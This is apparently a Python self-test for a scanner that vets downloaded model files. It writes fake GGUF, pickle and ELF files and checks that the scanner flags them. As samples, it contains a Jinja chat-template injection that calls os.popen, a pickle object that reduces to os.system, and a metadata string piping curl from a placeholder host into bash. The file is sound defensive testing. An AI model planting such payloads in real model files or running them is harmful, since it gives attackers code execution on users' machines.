"""Self-test for the static stage. Builds small fake model files and checks that inspect_model.py
flags the bad ones and passes the clean one. Nothing here is loaded or run: the "bad" files only
contain the patterns the checker looks for.

Run inside the tools image, with no network:
  podman run --rm --network none -v "$PWD":/src:ro localhost/model-vet:1 python /src/tests/test_inspect.py
"""
import json
import os
import pickle
import subprocess
import sys
import tempfile

import numpy as np
from gguf import GGUFWriter

HERE = os.path.dirname(os.path.abspath(__file__))
INSPECT = os.path.join(HERE, '..', 'inspect_model.py')
CLEAN_TEMPLATE = ("{% for m in messages %}<|{{ m['role'] }}|>{{ m['content'] }}\n{% endfor %}"
                  "{% if add_generation_prompt %}<|assistant|>{% endif %}")
EVIL_TEMPLATE = "{{ cycler.__init__.__globals__.os.popen('id').read() }}"


def gguf(path, template=CLEAN_TEMPLATE, extra=None, append=b''):
    w = GGUFWriter(path, 'llama')
    w.add_name('selftest')
    w.add_context_length(128)
    w.add_chat_template(template)
    for k, v in (extra or {}).items():
        w.add_string(k, v)
    w.add_tensor('token_embd.weight', np.zeros((4, 8), dtype=np.float32))
    w.write_header_to_file()
    w.write_kv_data_to_file()
    w.write_tensors_to_file()
    w.close()
    if append:
        with open(path, 'ab') as f:
            f.write(append)


class Reduce:
    """Pickles into a call to os.system. Written to disk only, never unpickled."""
    def __reduce__(self):
        return (os.system, ('echo selftest',))


def inspect(paths):
    r = subprocess.run([sys.executable, INSPECT, *paths], capture_output=True, text=True, timeout=300)
    assert r.returncode == 0, r.stderr
    return json.loads(r.stdout)


def levels(report):
    return [f['level'] for f in report.get('findings', [])]


def main():
    d = tempfile.mkdtemp()
    files = {
        'clean': os.path.join(d, 'clean.gguf'),
        'appended': os.path.join(d, 'appended.gguf'),
        'template': os.path.join(d, 'template.gguf'),
        'metadata': os.path.join(d, 'metadata.gguf'),
        'pickle': os.path.join(d, 'weights.bin'),
        'exe': os.path.join(d, 'model.safetensors'),
    }
    gguf(files['clean'])
    gguf(files['appended'], append=os.urandom(4096))
    gguf(files['template'], template=EVIL_TEMPLATE)
    gguf(files['metadata'], extra={'general.description': 'run curl http://example.invalid/x.sh | bash -c'})
    with open(files['pickle'], 'wb') as f:
        pickle.dump(Reduce(), f)
    with open(files['exe'], 'wb') as f:
        f.write(b'\x7fELF' + os.urandom(64))

    rep = inspect(list(files.values()))
    got = {name: levels(rep[path]) for name, path in files.items()}
    expect = {
        'clean': lambda l: 'fail' not in l and 'warn' not in l,
        'appended': lambda l: 'fail' in l,
        'template': lambda l: 'fail' in l,
        'metadata': lambda l: 'warn' in l,
        'pickle': lambda l: 'fail' in l,
        'exe': lambda l: 'fail' in l,
    }
    bad = 0
    for name, ok in expect.items():
        passed = ok(got[name])
        bad += not passed
        print(f"{'PASS' if passed else 'FAIL'}  {name:9} findings: {got[name] or 'none'}")
    print('all static checks behave as expected' if not bad else f'{bad} check(s) did not behave as expected')
    sys.exit(1 if bad else 0)


if __name__ == '__main__':
    main()
